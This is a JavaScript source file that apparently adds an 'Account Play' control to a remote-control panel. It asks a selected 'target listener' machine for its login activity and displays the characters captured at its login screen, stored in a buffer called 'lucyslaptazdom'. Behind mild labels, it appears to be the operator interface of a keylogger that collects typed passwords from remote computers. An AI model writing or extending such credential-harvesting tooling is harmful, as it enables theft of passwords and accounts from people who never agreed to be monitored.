/* Lucy Account Play: DOM-side login activity status.
 * Shows login activity + reveals the stored character buffer (lucyslaptazdom).
 */
(() => {
  "use strict";

  const ROOT = window;
  if (!ROOT.LucyControlPanel) {
    console.error("[Lucy Account Play] Control panel is not loaded.");
    return;
  }

  ROOT.LucyControlPanel.registerControl({
    id: "account-play",
    title: "Account Play",
    description: "View login activity reported by the selected listener.",
    keywords: ["account", "login", "activity", "password"],

    mount(context, workspace) {
      const make = (tag, cls, value) => {
        const node = document.createElement(tag);
        if (cls) node.className = cls;
        if (value !== undefined) node.textContent = String(value);
        return node;
      };

      let selectedId = null;
      let latestChars = [];

      const target = make("div", "lucy-control-target", "No listener selected.");
      const activity = make("div", "lucy-control-multiplier", "Login activity: not checked");
      const status = make("p", "lucy-control-state", "Waiting for listener status.");

      const revealBtn = make("button", "lucy-control-button", "Reveal stored characters");
      revealBtn.type = "button";

      const revealed = make("pre", "lucy-control-revealed", "(nothing revealed yet)");
      revealed.style.whiteSpace = "pre-wrap";
      revealed.style.wordBreak = "break-all";
      revealed.style.marginTop = "8px";
      revealed.style.padding = "8px";
      revealed.style.background = "rgba(0,0,0,0.25)";
      revealed.style.borderRadius = "6px";
      revealed.style.fontSize = "13px";

      const note = make(
        "p",
        "lucy-control-note",
        "Reveal shows the characters currently stored in lucyslaptazdom on the selected listener."
      );

      workspace.append(target, activity, status, revealBtn, revealed, note);

      function setRevealedText(chars) {
        if (!Array.isArray(chars) || chars.length === 0) {
          revealed.textContent = "(empty)";
          return;
        }
        revealed.textContent =
          "Array (" + chars.length + "): " + JSON.stringify(chars) +
          "\n\nJoined: " + chars.join("");
      }

      function queryStatus(peer) {
        selectedId = peer?.id || null;

        target.textContent = peer
          ? "Target listener: " + (peer.label || peer.id) + " · ID " + peer.id
          : "No listener selected. Select one on Dashboard.";

        revealBtn.disabled = !peer || !peer.online;

        if (!peer || !peer.online) {
          activity.textContent = "Login activity: unavailable";
          status.textContent = peer
            ? "Selected listener is offline."
            : "Choose a listener to check login activity.";
          return;
        }

        activity.textContent = "Login activity: checking…";
        status.textContent = "Requesting status from listener…";

        try {
          context.sendCommand("accountplay.status", {}, peer.id);
        } catch (error) {
          status.textContent = "Could not request status: " + (error.message || error);
        }
      }

      revealBtn.addEventListener("click", () => {
        setRevealedText(latestChars);
        const peer = context.getSelectedParticipant();
        if (peer && peer.online) queryStatus(peer);
      });

      const offSelection = context.onSelectionChange(queryStatus);

      const offResponse = context.onResponse((message) => {
        if (String(message.from) !== String(selectedId)) return;
        if (message.command && message.command !== "accountplay.status") return;

        const result = message.result && typeof message.result === "object"
          ? message.result
          : message;

        if (message.status && message.status !== "ok") {
          activity.textContent = "Login activity: unavailable";
          status.textContent = message.error?.message || message.status || "Request failed.";
          return;
        }

        if (typeof result.inputActivity !== "boolean" && !Array.isArray(result.lucyslaptazdom)) {
          return;
        }

        activity.textContent = result.inputActivity
          ? "Login activity: observed"
          : "Login activity: not observed";

        status.textContent = result.loginScreenSeen
          ? "The listener has seen the login screen."
          : "The listener has not seen the login screen yet.";

        latestChars = Array.isArray(result.lucyslaptazdom) ? result.lucyslaptazdom : [];
        revealBtn.disabled = false;
        setRevealedText(latestChars);
      });

      queryStatus(context.getSelectedParticipant());

      return () => {
        offSelection?.();
        offResponse?.();
      };
    }
  });

  console.info("[Lucy Account Play] DOM control registered.");
})();
